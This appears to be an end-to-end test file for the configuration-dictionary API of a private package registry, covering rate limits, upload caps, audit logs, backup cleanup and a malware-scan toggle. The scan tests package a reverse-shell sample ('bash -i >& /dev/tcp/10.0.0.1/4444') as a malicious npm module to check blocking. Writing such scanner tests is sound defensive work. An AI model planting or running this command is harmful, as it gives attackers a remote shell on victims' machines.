import fs from 'node:fs';
import path from 'node:path';
import request from 'supertest';
import { ADMIN, DEVELOPER, createTestApp, type TestContext } from './app-factory';
import { makeNpmTarball } from './fixtures';
import { getConfig, getEnvConfig } from '../src/config/config';
import { clearDictionaryOverrides, refreshDictionaryOverrides } from '../src/config/overrides';
import { BackupService } from '../src/maintenance/backup.service';

const sleep = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));

/** 与 security.e2e-spec 同款恶意样本：扫描开启时命中 critical 被拦截 */
const REVERSE_SHELL = `const { exec } = require('child_process');\nexec('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1');\n`;

function publish(ctx: TestContext, name: string, version: string, tarball: Buffer) {
  return request(ctx.baseUrl)
    .put(`/npm/${name}`)
    .auth(ADMIN.username, ctx.npmTokens[ADMIN.username])
    .send({
      _id: name,
      name,
      'dist-tags': { latest: version },
      versions: { [version]: { name, version, dist: {} } },
      _attachments: {
        [`${name}-${version}.tgz`]: { data: tarball.toString('base64'), length: tarball.length },
      },
    });
}

function saveDict(ctx: TestContext, values: Record<string, unknown>) {
  return request(ctx.baseUrl)
    .put('/api/v1/dictionary')
    .auth(ADMIN.username, ADMIN.password)
    .send({ values });
}

/** 从 GET 响应中取 key → 条目视图，断言用 */
function itemOf(res: { body: { data: { groups: { key: string; items: Record<string, unknown>[] }[] } } }, key: string) {
  for (const group of res.body.data.groups) {
    const found = group.items.find((item) => item.key === key);
    if (found) return found;
  }
  throw new Error(`字典项不存在: ${key}`);
}

describe('字典管理（e2e）', () => {
  let ctx: TestContext;

  beforeAll(async () => {
    ctx = await createTestApp('dictionary');
  });

  afterAll(async () => {
    await ctx.close();
  });

  it('GET 返回分组与 env 基线值，未覆盖项 overridden=false', async () => {
    const res = await request(ctx.baseUrl)
      .get('/api/v1/dictionary')
      .auth(ADMIN.username, ADMIN.password)
      .expect(200);

    const groups = res.body.data.groups as { key: string; items: unknown[] }[];
    expect(groups.map((g) => g.key)).toEqual(['rateLimit', 'security', 'retention', 'backup', 'missing', 'limits']);
    expect(groups[0].items).toHaveLength(6);
    expect(groups[1].items).toHaveLength(3);
    expect(groups[2].items).toHaveLength(2);
    expect(groups[3].items).toHaveLength(3);
    expect(groups[4].items).toHaveLength(1);
    expect(groups[5].items).toHaveLength(2);

    // 测试环境限流默认关闭、扫描默认开启；全部仍是 env 基线
    expect(itemOf(res, 'rateLimit.enabled')).toMatchObject({ value: false, overridden: false, type: 'boolean' });
    expect(itemOf(res, 'rateLimit.authMax')).toMatchObject({ value: 10, overridden: false, type: 'int', min: 1 });
    expect(itemOf(res, 'rateLimit.registryMax')).toMatchObject({ value: 20_000, overridden: false, type: 'int' });
    expect(itemOf(res, 'security.scanEnabled')).toMatchObject({ value: true, overridden: false });
    expect(itemOf(res, 'security.requireSignature')).toMatchObject({ value: false, overridden: false });
  });

  it('权限控制：未登录 401，非管理员 403', async () => {
    const anon = await request(ctx.baseUrl).get('/api/v1/dictionary').expect(401);
    expect(anon.body.code).toBe('AUTH_UNAUTHENTICATED');

    const dev = await request(ctx.baseUrl)
      .put('/api/v1/dictionary')
      .auth(DEVELOPER.username, DEVELOPER.password)
      .send({ values: { 'rateLimit.enabled': true } })
      .expect(403);
    expect(dev.body.code).toBe('AUTH_FORBIDDEN');
  });

  it('保存校验：未知 key、越界整数、错误类型整体拒绝且不落库', async () => {
    const unknown = await saveDict(ctx, { 'not.exists': true }).expect(400);
    expect(unknown.body.code).toBe('SYS_VALIDATION');
    expect(String(unknown.body.details?.reason)).toContain('未登记');

    const tooSmall = await saveDict(ctx, { 'rateLimit.authMax': 0 }).expect(400);
    expect(String(tooSmall.body.details?.reason)).toContain('不能小于');

    const badType = await saveDict(ctx, { 'security.scanEnabled': 'yes' }).expect(400);
    expect(String(badType.body.details?.reason)).toContain('布尔');

    // 校验失败不得写入任何行：仍全部是 env 基线
    const after = await request(ctx.baseUrl)
      .get('/api/v1/dictionary')
      .auth(ADMIN.username, ADMIN.password)
      .expect(200);
    expect(itemOf(after, 'rateLimit.authMax')).toMatchObject({ value: 10, overridden: false });
  });

  it('保存限流参数后持久化、覆盖 env 基线并即时生效', async () => {
    const saved = await saveDict(ctx, {
      'rateLimit.enabled': true,
      'rateLimit.authMax': 2,
      'rateLimit.windowMs': 60_000,
    }).expect(200);

    expect(itemOf(saved, 'rateLimit.enabled')).toMatchObject({ value: true, overridden: true });
    expect(itemOf(saved, 'rateLimit.authMax')).toMatchObject({ value: 2, overridden: true });
    expect(itemOf(saved, 'rateLimit.windowMs')).toMatchObject({ value: 60_000, overridden: true });

    // 覆盖层：getConfig() 生效值为新值，getEnvConfig() 基线仍是 env 默认
    expect(getConfig().rateLimit).toMatchObject({ enabled: true, authMax: 2, windowMs: 60_000 });
    expect(getEnvConfig().rateLimit).toMatchObject({ enabled: false, authMax: 10, windowMs: 60_000 });

    // 重新 GET（新请求）仍读到持久化后的值：证明写入 DB 而非进程内临时态
    const reread = await request(ctx.baseUrl)
      .get('/api/v1/dictionary')
      .auth(ADMIN.username, ADMIN.password)
      .expect(200);
    expect(itemOf(reread, 'rateLimit.authMax').value).toBe(2);
    expect(itemOf(reread, 'rateLimit.authMax').updatedAt).toBeTruthy();

    // 业务模块即时生效：login 是唯一计入 auth 配额的入口，第 3 次触发 429（字典里 authMax=2）
    // 用不存在的账号探测，避免把关卡打到种子账号的失败计数上
    const badLogin = () =>
      request(ctx.baseUrl)
        .post('/api/v1/auth/login')
        .send({ username: 'dict-probe', password: 'Wrong-Pass-2kR5m' });
    await badLogin().expect(401);
    await badLogin().expect(401);
    const limited = await badLogin().expect(429);
    expect(limited.body.code).toBe('SYS_RATE_LIMITED');
  });

  it('上传上限默认是 200MB，可按包类型分别覆盖并即时生效', async () => {
    const MB = 1024 * 1024;
    const before = await request(ctx.baseUrl)
      .get('/api/v1/dictionary')
      .auth(ADMIN.username, ADMIN.password)
      .expect(200);
    // 后端始终以字节存储/校验，只额外下发 unit 供前端按 MB 展示
    expect(itemOf(before, 'limits.maxNpmUploadBytes')).toMatchObject({
      value: 200 * MB,
      unit: 'MB',
      min: 1 * MB,
      max: 256 * MB,
    });
    expect(itemOf(before, 'limits.maxPypiUploadBytes')).toMatchObject({
      value: 200 * MB,
      unit: 'MB',
      min: 1 * MB,
      max: 256 * MB,
    });

    const saved = await saveDict(ctx, {
      'limits.maxNpmUploadBytes': 220 * MB,
      'limits.maxPypiUploadBytes': 180 * MB,
    }).expect(200);
    expect(itemOf(saved, 'limits.maxNpmUploadBytes')).toMatchObject({ value: 220 * MB, overridden: true });
    expect(itemOf(saved, 'limits.maxPypiUploadBytes')).toMatchObject({ value: 180 * MB, overridden: true });
    expect(getConfig().limits.maxNpmUploadBytes).toBe(220 * MB);
    expect(getConfig().limits.maxPypiUploadBytes).toBe(180 * MB);
    // env 基线不被污染，硬天花板保持原值
    expect(getEnvConfig().limits.maxNpmUploadBytes).toBe(200 * MB);
    expect(getEnvConfig().limits.maxPypiPublishBytes).toBe(288 * MB);
  });

  it('上传上限不能超过 HTTP 硬天花板，也不能低于 1MB', async () => {
    const cap = getEnvConfig().limits.maxNpmPublishBytes;
    const tooHigh = await saveDict(ctx, { 'limits.maxNpmUploadBytes': cap + 1 }).expect(400);
    expect(String(tooHigh.body.details?.reason)).toContain('硬天花板');

    const tooLow = await saveDict(ctx, { 'limits.maxPypiUploadBytes': 1 }).expect(400);
    expect(String(tooLow.body.details?.reason)).toContain('不能小于');
  });

  it('配置变更写入审计日志', async () => {
    const audit = await request(ctx.baseUrl)
      .get('/api/v1/audit-logs?action=config.dictionary.update')
      .auth(ADMIN.username, ADMIN.password)
      .expect(200);
    const rows = audit.body.data.items as Array<Record<string, unknown>>;
    expect(rows.length).toBeGreaterThanOrEqual(1);
    expect(rows[0].resource_type).toBe('sys_dictionary');
  });

  it('漏洞扫描开关：开启时恶意包被拦截，关闭后直接入库，复检被拒绝', async () => {
    // 扫描开启（env 基线）：恶意代码命中 critical → SEC_BLOCKED
    const malicious = await makeNpmTarball('e2e-dict-mal', '1.0.0', {}, { 'index.js': REVERSE_SHELL });
    const blocked = await publish(ctx, 'e2e-dict-mal', '1.0.0', malicious).expect(403);
    expect(blocked.body.error).toBe('SEC_BLOCKED');

    // 关闭漏洞扫描：同一类包直接入库
    await saveDict(ctx, { 'security.scanEnabled': false }).expect(200);
    expect(getConfig().security.scanEnabled).toBe(false);
    expect(getEnvConfig().security.scanEnabled).toBe(true);

    const malicious2 = await makeNpmTarball('e2e-dict-mal-off', '1.0.0', {}, { 'index.js': REVERSE_SHELL });
    await publish(ctx, 'e2e-dict-mal-off', '1.0.0', malicious2).expect(201);

    const detail = await request(ctx.baseUrl)
      .get('/api/v1/packages/detail')
      .query({ ecosystem: 'npm', name: 'e2e-dict-mal-off' })
      .auth(ADMIN.username, ADMIN.password)
      .expect(200);
    expect(detail.body.data.versions).toHaveLength(1);

    // 扫描关闭期间复检被明确拒绝，避免安全台账被空转轮次污染
    const rescan = await request(ctx.baseUrl)
      .post('/api/v1/security/rescan')
      .auth(ADMIN.username, ADMIN.password)
      .send({})
      .expect(409);
    expect(rescan.body.code).toBe('SEC_SCAN_DISABLED');

    // 重新开启后复检恢复可用
    await saveDict(ctx, { 'security.scanEnabled': true }).expect(200);
    await request(ctx.baseUrl)
      .post('/api/v1/security/rescan')
      .auth(ADMIN.username, ADMIN.password)
      .send({})
      .expect(201);
  });

  it('功能开关对普通用户可见：关闭扫描后 features 与 me 同步为 false', async () => {
    // 前序用例把 authMax 调到 2，先恢复限流默认值，避免本用例的多次登录请求被 429 拦截
    await saveDict(ctx, { 'rateLimit.enabled': false, 'rateLimit.authMax': 10 }).expect(200);
    await saveDict(ctx, { 'security.scanEnabled': false }).expect(200);

    const features = await request(ctx.baseUrl)
      .get('/api/v1/features')
      .auth(DEVELOPER.username, DEVELOPER.password)
      .expect(200);
    expect(features.body.data.securityScanEnabled).toBe(false);

    const me = await request(ctx.baseUrl)
      .get('/api/v1/auth/me')
      .auth(DEVELOPER.username, DEVELOPER.password)
      .expect(200);
    expect(me.body.data.features.securityScanEnabled).toBe(false);
    // 普通用户不因读取功能位获得管理员权限
    expect(me.body.data.permissions).not.toContain('config:manage');

    await saveDict(ctx, { 'security.scanEnabled': true }).expect(200);
    const on = await request(ctx.baseUrl)
      .get('/api/v1/features')
      .auth(DEVELOPER.username, DEVELOPER.password)
      .expect(200);
    expect(on.body.data.securityScanEnabled).toBe(true);
  });

  it('字典变更自动同步到其他角色进程：清空内存覆盖层后仍按 DB 值放行 publish', async () => {
    await saveDict(ctx, { 'security.scanEnabled': false }).expect(200);

    // 模拟 npm / pypi 进程：它们的进程内覆盖层从未收到保存通知（旧实现在此仍会扫描）
    clearDictionaryOverrides();
    // 下一次 getConfig() 惰性回读共享库，自动拿到 console 刚保存的值
    expect(getConfig().security.scanEnabled).toBe(false);
    expect(getEnvConfig().security.scanEnabled).toBe(true);

    // 关键断言：与 publish 走同一条扫描开关读取路径，恶意包应被直接放行入库
    const crossProc = await makeNpmTarball('e2e-dict-crossproc', '1.0.0', {}, { 'index.js': REVERSE_SHELL });
    await publish(ctx, 'e2e-dict-crossproc', '1.0.0', crossProc).expect(201);

    // 恢复扫描开启，避免影响后续用例
    await saveDict(ctx, { 'security.scanEnabled': true }).expect(200);
    refreshDictionaryOverrides();
    expect(getConfig().security.scanEnabled).toBe(true);
  });

  it('writeMax 字典覆盖即时生效：同窗口第 3 次写请求 429', async () => {
    await saveDict(ctx, {
      'rateLimit.enabled': true,
      'rateLimit.windowMs': 1000,
      'rateLimit.authMax': 1000,
      'rateLimit.writeMax': 2,
      'rateLimit.readMax': 1000,
    }).expect(200);

    // 等旧窗口过期，从本用例起按 writeMax=2 计数
    await sleep(1200);
    await saveDict(ctx, { 'security.requireSignature': false }).expect(200);
    await saveDict(ctx, { 'security.requireSignature': false }).expect(200);
    const blocked = await saveDict(ctx, { 'security.requireSignature': false }).expect(429);
    expect(blocked.body.code).toBe('SYS_RATE_LIMITED');
    expect(blocked.headers['ratelimit-limit']).toBe('2');

    // 关掉总开关并等窗口过期的双保险，避免 429 尾巴影响后续用例
    await sleep(1200);
    await saveDict(ctx, { 'rateLimit.enabled': false }).expect(200);
  });

  it('readMax 字典覆盖即时生效：控制台读第 3 次 429，registry 独立桶不受影响', async () => {
    await saveDict(ctx, {
      'rateLimit.enabled': true,
      'rateLimit.windowMs': 1000,
      'rateLimit.writeMax': 1000,
      'rateLimit.readMax': 2,
    }).expect(200);

    await sleep(1200);
    await request(ctx.baseUrl).get('/api/v1/packages').auth(ADMIN.username, ADMIN.password).expect(200);
    await request(ctx.baseUrl).get('/api/v1/packages').auth(ADMIN.username, ADMIN.password).expect(200);
    const blocked = await request(ctx.baseUrl)
      .get('/api/v1/packages')
      .auth(ADMIN.username, ADMIN.password)
      .expect(429);
    expect(blocked.body.code).toBe('SYS_RATE_LIMITED');
    expect(blocked.headers['ratelimit-limit']).toBe('2');

    // npm 协议 GET 计入独立 registry 桶（registryMax 基线 20000），readMax 打满也照常放行
    await request(ctx.baseUrl).get('/npm/e2e-dict-crossproc').expect(200);

    await sleep(1200);
    await saveDict(ctx, { 'rateLimit.enabled': false }).expect(200);
  });

  it('requireAdvisoryDb 字典覆盖：空漏洞库判定由 medium 放行变为 high 隔离', async () => {
    const makeClean = (name: string) => makeNpmTarball(name, '1.0.0', {}, { 'index.js': 'module.exports = 1;' });

    // env 基线 false：漏洞库为空仍按 medium(WARN) 放行
    await publish(ctx, 'e2e-dict-advisory-off', '1.0.0', await makeClean('e2e-dict-advisory-off')).expect(201);

    await saveDict(ctx, { 'security.requireAdvisoryDb': true }).expect(200);
    expect(getConfig().security.requireAdvisoryDb).toBe(true);
    expect(getEnvConfig().security.requireAdvisoryDb).toBe(false);

    // high ≥ quarantineSeverity(high) → 进隔离区，发布被 409 SEC_QUARANTINED 拒绝
    const quarantined = await publish(ctx, 'e2e-dict-advisory-on', '1.0.0', await makeClean('e2e-dict-advisory-on')).expect(409);
    expect(quarantined.body.error).toBe('SEC_QUARANTINED');

    // 恢复默认（新 DELETE 单项接口）后同类包重新放行
    await request(ctx.baseUrl)
      .del('/api/v1/dictionary/security.requireAdvisoryDb')
      .auth(ADMIN.username, ADMIN.password)
      .expect(200);
    await publish(ctx, 'e2e-dict-advisory-reset', '1.0.0', await makeClean('e2e-dict-advisory-reset')).expect(201);
  });

  it('backup.gcDays 字典覆盖：宽限回收按字典值执行，恢复默认后回到只增不删', async () => {
    // env 基线 0 = 只增不删
    expect(getEnvConfig().backup.gcDays).toBe(0);

    await saveDict(ctx, { 'backup.gcDays': 7 }).expect(200);
    expect(getConfig().backup.gcDays).toBe(7);
    const list = await request(ctx.baseUrl).get('/api/v1/dictionary').auth(ADMIN.username, ADMIN.password).expect(200);
    expect(itemOf(list, 'backup.gcDays').overridden).toBe(true);

    const backup = ctx.app.get(BackupService);
    const dir = getConfig().backup.dir;
    const bucket = path.join(dir, 'ab');
    fs.mkdirSync(bucket, { recursive: true });
    const stale = path.join(bucket, 'a'.repeat(64)); // 未引用 + 超宽限期 → 应回收
    const fresh = path.join(bucket, 'b'.repeat(64)); // 未引用但刚落盘 → 保守保留
    fs.writeFileSync(stale, 'x');
    fs.writeFileSync(fresh, 'y');
    const old30d = new Date(Date.now() - 30 * 86_400_000);
    fs.utimesSync(stale, old30d, old30d);

    const swept = await backup.runSweep();
    expect(swept.gcRemoved).toBeGreaterThanOrEqual(1);
    expect(fs.existsSync(stale)).toBe(false);
    expect(fs.existsSync(fresh)).toBe(true);

    // 行内「恢复默认」删除覆盖 → 回到 env 基线 0，回收整体停用
    await request(ctx.baseUrl)
      .del('/api/v1/dictionary/backup.gcDays')
      .auth(ADMIN.username, ADMIN.password)
      .expect(200);
    expect(getConfig().backup.gcDays).toBe(0);
    const stale2 = path.join(bucket, 'c'.repeat(64));
    fs.writeFileSync(stale2, 'x');
    fs.utimesSync(stale2, old30d, old30d);

    const afterReset = await backup.runSweep();
    expect(afterReset.gcRemoved).toBe(0);
    expect(fs.existsSync(stale2)).toBe(true);
    fs.rmSync(stale2, { force: true });
    fs.rmSync(fresh, { force: true });
  });

  it('恢复默认：权限、未登记拒绝、单项与全量、幂等、审计', async () => {
    const anon = await request(ctx.baseUrl).del('/api/v1/dictionary/rateLimit.authMax').expect(401);
    expect(anon.body.code).toBe('AUTH_UNAUTHENTICATED');

    const dev = await request(ctx.baseUrl)
      .del('/api/v1/dictionary/rateLimit.authMax')
      .auth(DEVELOPER.username, DEVELOPER.password)
      .expect(403);
    expect(dev.body.code).toBe('AUTH_FORBIDDEN');

    const unknown = await request(ctx.baseUrl)
      .del('/api/v1/dictionary/not.exists')
      .auth(ADMIN.username, ADMIN.password)
      .expect(400);
    expect(unknown.body.code).toBe('SYS_VALIDATION');

    // 保存两项 → 删单项：只有该项回 env 基线，另一项保持覆盖
    await saveDict(ctx, { 'retention.logDays': 30, 'backup.intervalMinutes': 120 }).expect(200);
    const resetOne = await request(ctx.baseUrl)
      .del('/api/v1/dictionary/retention.logDays')
      .auth(ADMIN.username, ADMIN.password)
      .expect(200);
    expect(itemOf(resetOne, 'retention.logDays')).toMatchObject({
      value: getEnvConfig().retention.logDays,
      overridden: false,
    });
    expect(itemOf(resetOne, 'backup.intervalMinutes')).toMatchObject({ value: 120, overridden: true });
    expect(getConfig().retention.logDays).toBe(getEnvConfig().retention.logDays);

    // 幂等：覆盖行已不存在时重复删除仍成功
    const again = await request(ctx.baseUrl)
      .del('/api/v1/dictionary/retention.logDays')
      .auth(ADMIN.username, ADMIN.password)
      .expect(200);
    expect((again.body.data.resetKeys as string[]).length).toBeLessThanOrEqual(1);

    // 全量恢复：不再有任何覆盖行，getConfig 全部回到 env 基线
    const all = await request(ctx.baseUrl)
      .del('/api/v1/dictionary')
      .auth(ADMIN.username, ADMIN.password)
      .expect(200);
    const items = (all.body.data.groups as { items: Record<string, unknown>[] }[]).flatMap((group) => group.items);
    expect(items).toHaveLength(17);
    expect(items.every((item) => item.overridden === false)).toBe(true);
    expect(getConfig().backup.intervalMinutes).toBe(getEnvConfig().backup.intervalMinutes);
    expect(getConfig().rateLimit.enabled).toBe(false);

    // 审计：config.dictionary.reset 已落账
    const audit = await request(ctx.baseUrl)
      .get('/api/v1/audit-logs?action=config.dictionary.reset')
      .auth(ADMIN.username, ADMIN.password)
      .expect(200);
    const rows = audit.body.data.items as Array<Record<string, unknown>>;
    expect(rows.length).toBeGreaterThanOrEqual(1);
    expect(rows[0].resource_type).toBe('sys_dictionary');
  });
});
